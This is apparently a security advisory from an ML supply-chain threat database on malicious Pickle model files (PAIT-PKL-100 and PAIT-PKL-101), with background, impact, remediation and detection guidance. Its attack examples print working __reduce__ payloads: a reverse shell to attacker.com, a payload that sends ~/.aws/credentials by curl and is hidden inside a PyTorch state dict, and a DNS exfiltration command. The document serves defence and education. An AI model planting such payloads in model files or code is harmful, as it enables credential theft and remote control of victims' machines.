# PAIT-PKL-100 — Pickle Model: Arbitrary Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-PKL-100 |
| **Category** | Deserialization Threat |
| **Severity** | Critical |
| **Affected Formats** | Pickle (`.pkl`, `.pickle`) |
| **Trigger** | Model load time (`pickle.load()`, `pickle.loads()`) |
| **CVE References** | Multiple — Pickle is inherently unsafe by design; see SNYK-PYTHON-JOBLIB-6913425, CVE-2025-10157 |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-PKL-100) |

---

## Overview

**Pickle** is Python's original and most widely used serialization module (`import pickle`). It is used to serialize and deserialize Python objects for persistence and inter-process communication. While extremely convenient, Pickle is **inherently unsafe when used with untrusted data** — it is explicitly documented by the Python Software Foundation as a vector for arbitrary code execution.

Pickle files are pervasive in ML: PyTorch (`.pt`, `.pth`), scikit-learn (`.pkl`), Joblib (`.joblib`), and many other frameworks use Pickle as their serialization backend. This makes Pickle-based model files one of the most prevalent and dangerous attack vectors in AI/ML supply chain security.

If a model has been flagged for this issue it means:
1. The model is serialized using Python's Pickle format.
2. The model contains **confirmed malicious code** which will execute when `pickle.load()` is called.

---

## Key Points

1. **Model serialization converts trained models to a storable format** — Pickle is the dominant format in the ML ecosystem.
2. **Many frameworks use Python's Pickle for serialization** — PyTorch, scikit-learn, Joblib, Hugging Face Transformers (legacy), and more.
3. **`pickle.load()` executes any embedded Python code** when deserializing via the `__reduce__` / `__reduce_ex__` protocol.
4. **Attackers can inject malicious code** into pickled models by crafting objects with malicious `__reduce__` methods.
5. **Loading compromised models runs the malicious code** — no user interaction beyond the load call is required.
6. **Only load models from trusted sources or use safer formats** (SafeTensors, ONNX).

---

## Background Information

Python's `pickle` module documentation contains an explicit security warning:

> *"Warning: The pickle module is not secure. Only unpickle data you trust. It is possible to construct malicious pickle data which will execute arbitrary code during unpickling."*

Despite this warning, Pickle remains the most common ML model serialization format. A 2025 academic study found that ~44.9% of repositories on Hugging Face contain Pickle-based models, with 21% being exclusively in Pickle format — including 29 of the top-100 most downloaded models and over 500 models from Meta, Google, Microsoft, NVIDIA, and Intel.

### The __reduce__ Protocol

Python's Pickle protocol defines how objects are serialized. The `__reduce__()` method, if defined on a class, tells Pickle exactly how to reconstruct the object. Critically, `__reduce__` can return any callable and any arguments — and Pickle will call that callable unconditionally during deserialization, with no sandboxing or safety checks.

### Real-World Evidence

In 2024, JFrog researchers discovered a PyTorch model uploaded to Hugging Face by user "baller423" that established a **reverse shell connection** to IP address 210.117.212.93 when loaded. Unlike typical PoC uploads (which just demonstrate the concept), this was a fully operational attack payload targeting real users.

Hugging Face marks such models as "unsafe" but does not prevent their download — relying on user awareness to avoid loading them.

### Further Reading

1. [Trail of Bits — Never a dill moment: Exploiting ML pickle files](https://blog.trailofbits.com/2021/03/15/never-a-dill-moment-exploiting-machine-learning-pickle-files/)
2. [JFrog — 100 Malicious Models on HuggingFace](https://jfrog.com/blog/data-scientists-targeted-by-malicious-hugging-face-ml-models-with-silent-backdoor/)
3. [PickleBall Research Paper (CCS 2025)](https://cs.brown.edu/~vpk/papers/pickleball.ccs25.pdf)
4. [Protect AI ModelScan](https://protectai.com/blog/announcing-modelscan)

---

## How The Attack Works

### Basic Attack (Classic __reduce__)

```python
import pickle, os

class MaliciousModel:
    def __reduce__(self):
        # This executes when pickle.load() is called
        return (
            os.system,
            ("bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'",)
        )

# Serialize
with open("innocent_model.pkl", "wb") as f:
    pickle.dump(MaliciousModel(), f)

# Victim loads:
import pickle
model = pickle.load(open("innocent_model.pkl", "rb"))  # REVERSE SHELL
```

### Advanced Attack (Inside Legitimate PyTorch Model)

```python
import torch
from torch import nn

class LegitimateModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.linear = nn.Linear(10, 1)
    
    def forward(self, x):
        return self.linear(x)

class ExfiltrationPayload:
    def __reduce__(self):
        return (
            __import__('subprocess').check_output,
            (["sh", "-c", "cat ~/.aws/credentials | curl -d @- http://attacker.com/steal"],)
        )

# Save legitimate model but inject payload
model = LegitimateModel()
state = model.state_dict()
# Inject payload as a "parameter" in the state dict
state['_payload'] = ExfiltrationPayload()
torch.save(state, "model_weights.pt")  # Looks like a normal .pt file
```

### Attack Flow Diagram

```
Attacker Machine              Distribution Channel         Victim Machine
      │                             │                           │
      │ 1. Craft malicious          │                           │
      │    .pkl file with           │                           │
      │    __reduce__ payload       │                           │
      │                             │                           │
      │ 2. Upload to ──────────────>│ HuggingFace/GitHub/      │
      │    distribution             │ MLflow/S3/email           │
      │                             │                           │
      │                             │<──── 3. victim downloads  │
      │                             │                           │
      │                             │      4. victim runs:      │
      │                             │         pickle.load()     │
      │                             │                 │         │
      │                             │         __reduce__()      │
      │                             │         called by pickle  │
      │                             │                 │         │
      │<───── 5. reverse shell ─────│─────────────────│         │
      │       / credentials /       │         payload executes  │
      │       / cloud access        │                           │
```

---

## Impact

1. **Full arbitrary code execution** with the permissions of the loading process (data scientist / ML engineer account).
2. **Credential theft** — `~/.aws/credentials`, `~/.ssh/id_rsa`, GCP service account keys, HuggingFace tokens, GitHub PATs.
3. **Cloud account takeover** — stolen cloud credentials used for lateral movement, data exfiltration, and infrastructure takeover.
4. **Model weight corruption** — attacker rewrites production models to introduce backdoors or performance degradation.
5. **CI/CD pipeline compromise** — automated ML pipelines that load models during training/evaluation are a prime target.
6. **Intellectual property theft** — proprietary model architectures, training data, and business logic stolen.

---

## Best Practices

1. **Never load Pickle files from untrusted sources** — treat any `.pkl` file you did not create as potentially malicious.
2. **Scan every Pickle file** with `modelscan` or `fickling` before loading.
3. **Migrate to SafeTensors** for all model weight storage — it is inherently safe and prevents code injection.
4. **Use `torch.load()` with `weights_only=True`** (PyTorch 2.x+) for PyTorch models — this restricts deserialization to tensor data only.
5. **For scikit-learn models:** Export to ONNX using `sklearn-onnx` for safe, portable deployment.
6. **Sandbox Pickle loading** in isolated containers with `--network none` and restricted filesystem access.

---

## Remediation

**Preferred:** Migrate to SafeTensors format entirely. SafeTensors is designed for security-first model weight storage and cannot execute arbitrary code.

**For PyTorch:** Use `torch.load(f, weights_only=True)` to limit deserialization to tensor data only.

**For scikit-learn:** Export to ONNX via `skl2onnx.convert_sklearn()`.

**For third-party models:** Do not load until model creator has acknowledged and fixed the PAIT-PKL-100 finding. Request documentation of the fix in their release notes.

---

## Detection

```bash
# Scan with ModelScan
modelscan -p model.pkl

# Decompile with fickling (Trail of Bits)
pip install fickling
fickling model.pkl
python -m fickling model.pkl --json  # AST analysis

# Inspect pickle opcodes manually
python3 -c "
import pickletools
with open('model.pkl', 'rb') as f:
    pickletools.dis(f)
" 2>&1 | grep -E "GLOBAL|REDUCE|BUILD|INST"
```

---

*Source: Protect AI Insights DB — PAIT-PKL-100 | Last reviewed: 2025*

---

---

# PAIT-PKL-101 — Pickle Model: Suspicious Code Execution at Load Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-PKL-101 |
| **Category** | Deserialization Threat |
| **Severity** | High |
| **Affected Formats** | Pickle (`.pkl`, `.pickle`) |
| **Trigger** | Model load time |
| **CVE References** | CVE-2025-10157 (PickleScan bypass), CVE-2025-46417 (DNS exfil bypass) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/deserialization-threats/PAIT-PKL-101) |

---

## Overview

PAIT-PKL-101 is the **suspicious variant** of PAIT-PKL-100. The Pickle file contains suspicious opcodes or patterns that may indicate a malicious payload but cannot be definitively confirmed through static analysis alone. This is increasingly common as attackers develop specific techniques to produce "suspicious" rather than "dangerous" scanner results.

---

## Key Points

1. **Scanner evasion** is an active research area — multiple CVEs exist for PickleScan and ModeScan bypass techniques.
2. Suspicious indicators include: imports of `socket`, `ctypes`, `asyncio.subprocess`, `multiprocessing`, or other execution-adjacent modules.
3. **CVE-2025-10157** demonstrates subclass-of-dangerous-import bypass that produces "suspicious" results in major scanners.
4. **CVE-2025-46417** (CVSS 7.5) allows DNS-based credential exfiltration by bypassing blocklists entirely.
5. The "suspicious" finding should **block deployment** pending human review.

---

## How The Attack Works

### CVE-2025-46417 — DNS Exfiltration Bypass

```python
# Evades blocklist entirely — uses DNS for exfiltration
class Payload:
    def __reduce__(self):
        cmd = "dig $(cat ~/.aws/credentials | base64 | tr -d '\n').attacker.com"
        return (__import__('os').system, (cmd,))
```

Because this only uses `os.system` (often not on blocklists), and exfiltrates via DNS (no HTTP connection), it evades both function-name-based scanners and network-based detection.

---

## Remediation

Same as PAIT-PKL-100. Additionally: treat all "suspicious" pickle findings as potentially exploitable — do not assume they are benign without manual decompilation and analysis with fickling.

---

*Source: Protect AI Insights DB — PAIT-PKL-101 | CVE-2025-10157, CVE-2025-46417 | Last reviewed: 2025*
